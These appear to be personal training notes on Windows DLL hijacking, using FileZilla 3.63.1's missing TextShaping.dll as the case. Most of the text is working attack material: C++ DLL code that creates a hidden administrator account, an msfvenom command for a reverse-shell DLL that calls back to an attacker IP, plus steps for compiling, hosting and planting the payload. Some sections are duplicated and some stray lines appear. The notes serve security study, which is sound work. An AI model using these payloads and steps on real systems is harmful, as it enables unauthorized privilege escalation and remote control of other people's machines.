
## 🧱 17.2.2 – DLL Hijacking

### 🎯 Objective
Use DLL hijacking to elevate privileges via a vulnerable application that loads a missing DLL from a writable directory.

---

## 🧠 Concepts

**DLLs** (Dynamic Link Libraries):
- Contain code/resources reused by multiple programs.
- DLLs load via a defined **search order**.

### 🔍 Default DLL Search Order (Safe Mode)
1. App’s directory
2. System directory
3. 16-bit system dir
4. Windows directory
5. **Current directory**
6. `PATH` environment dirs

### 🔓 Vulnerability Types
- **Missing DLL** (attempted load fails; we can supply it)
- **Writable DLL path** (we can replace/plant our own)

---

## 🛠️ Scenario: FileZilla DLL Hijack

- App: **FileZilla FTP Client v3.63.1**
- Attempts to load `TextShaping.dll` from its own directory.
- If missing, will continue execution (vulnerable).

---

## 🔍 Enumeration

### List Installed Apps
```powershell
Get-ItemProperty "HKLM:\SOFTWARE\Wow6432Node\Microsoft\Windows\CurrentVersion\Uninstall\*" | select displayname
```

- Found `FileZilla FTP Client`

### Check for Write Access
```powershell
echo "test" > 'C:\FileZilla\FileZilla FTP Client\test.txt'
type 'C:\FileZilla\FileZilla FTP Client\test.txt'
# → ✅ writable!
```
```
echo "test" > 'C:\Program Files\MilleGPG5\test.txt'

```

---

## 📈 Identify Missing DLL

1. Run `Procmon` as Admin (e.g. user `BackupAdmin`)
2. Filter for:
   - `Process Name is filezilla.exe`
   - `Operation is CreateFile`
   - `Path contains TextShaping.dll`
3. Observe:
   - `NAME NOT FOUND` in app dir
   - Then system DLL loads from `System32`

➡️ **Target**: Place `TextShaping.dll` in FileZilla directory.

---

## 🧬 Create Malicious DLL

### 📄 C++ DLL Code (Creates Admin `dave3`)
```cpp
#include <stdlib.h>
#include <windows.h>

BOOL APIENTRY DllMain(HANDLE hModule, DWORD ul_reason_for_call, LPVOID lpReserved)
{
    switch (ul_reason_for_call)
    {
        case DLL_PROCESS_ATTACH:
            system("net user dave3 password123! /add");
            system("net localgroup administrators dave3 /add");
            break;
        case DLL_THREAD_ATTACH:
        case DLL_THREAD_DETACH:
        case DLL_PROCESS_DETACH:
            break;
    }
    return TRUE;
}
```

### MSFVenom

```
msfvenom -p windows/x64/shell_reverse_tcp LHOST=192.168.45.184 LPORT=9999 -f dll -o EnterpriseServiceOptional.dll
```
### 🔧 Cross-Compile on Kali
```bash
x86_64-w64-mingw32-gcc TextShaping.cpp --shared -o TextShaping.dll
```

---

## 🚚 Deploy DLL

### Host file via Python Web Server
```bash
python3 -m http.server 80
```

### Download DLL to target
```powershell
iwr -uri http://<KALI-IP>/TextShaping.dll -OutFile 'C:\FileZilla\FileZilla FTP Client\TextShaping.dll'
```

---

## 🎯 Trigger Execution

- Do **not** run FileZilla as `steve` → insufficient privs.
- Wait for a **privileged user** to run the app.
- When that happens, `TextShaping.dll` is loaded → our code runs.

---

## ✅ Verify Privilege Escalation
```powershell
net user
net localgroup administrators
```

#### Output:
```
User: dave3 ✅
Group: administrators ✅
```

---

### ⚙️ Option 2: Shell Access Only (No RDP)

Use [Sysinternals Procmon CLI Alternative] `procmon64.exe /Backingfile`:

#### 🧪 Steps:
1. Upload **Procmon64.exe** to target
2. Run headless logging:
```cmd
.\procmon64.exe /Quiet /Minimized /Backingfile C:\Users\Public\logs.pml /AcceptEula
```

3. Launch target app (e.g., FileZilla)
4. Stop Procmon after execution:
```cmd
procmon64.exe /Terminate
```

5. Convert `.pml` to readable CSV (on your machine or victim):
```cmd
procmon64.exe /OpenLog C:\Users\Public\logs.pml /SaveAs C:\Users\Public\logs.csv /SaveAsCSV
```

6. Download and inspect:
```powershell
# From your shell:
certutil -urlcache -split -f http://<YOUR-IP>/procmon64.exe procmon64.exe
iwr http://<YOUR-IP>/logs.csv -OutFile logs.csv
```

7. Search in logs:
```bash
grep -i "TextShaping.dll" logs.csv
```

---

## 🧬 Create Malicious DLL

### 📄 C++ DLL Code (Creates Admin `dave3`)
```cpp
#include <stdlib.h>
#include <windows.h>

BOOL APIENTRY DllMain(HANDLE hModule, DWORD ul_reason_for_call, LPVOID lpReserved)
{
    switch (ul_reason_for_call)
    {
        case DLL_PROCESS_ATTACH:
            system("net user dave3 password123! /add");
            system("net localgroup administrators dave3 /add");
            break;
    }
    return TRUE;
}
```

### 🔧 Cross-Compile on Kali
```bash
x86_64-w64-mingw32-gcc TextShaping.cpp --shared -o TextShaping.dll
```

---

## 🚚 Deploy DLL

### Host file via Python Web Server
```bash
python3 -m http.server 80
```

### Download DLL to target
```powershell
iwr -uri http://<KALI-IP>/TextShaping.dll -OutFile 'C:\FileZilla\FileZilla FTP Client\TextShaping.dll'
```

---

## 🎯 Trigger Execution

- Do **not** run FileZilla as `steve` → insufficient privileges
- Wait for a **privileged user** (e.g., `BackupAdmin`) to run FileZilla
- When run → `TextShaping.dll` is loaded → malicious `DllMain()` executes

---

## ✅ Verify Privilege Escalation
```powershell
net user
net localgroup administrators
```

#### Output:
```
User: dave3 ✅
Group: administrators ✅
```

---

## 🧠 Summary

- 🧱 DLL hijack works if:
  - App tries to load a **missing DLL**
  - Target directory is **writable**
- 🧬 Custom malicious DLL triggers code via `DLL_PROCESS_ATTACH`
- 🕵️ Use `Procmon` to identify DLL load attempts
- 🧑‍💻 **Headless Procmon logging** works via shell-only access

---

✅ **Success**: Gained admin by dropping `TextShaping.dll` into a writable app dir and waiting for privileged execution.

```
net start [SERVICE NAME]
net stop [SERVICE NAME]
```
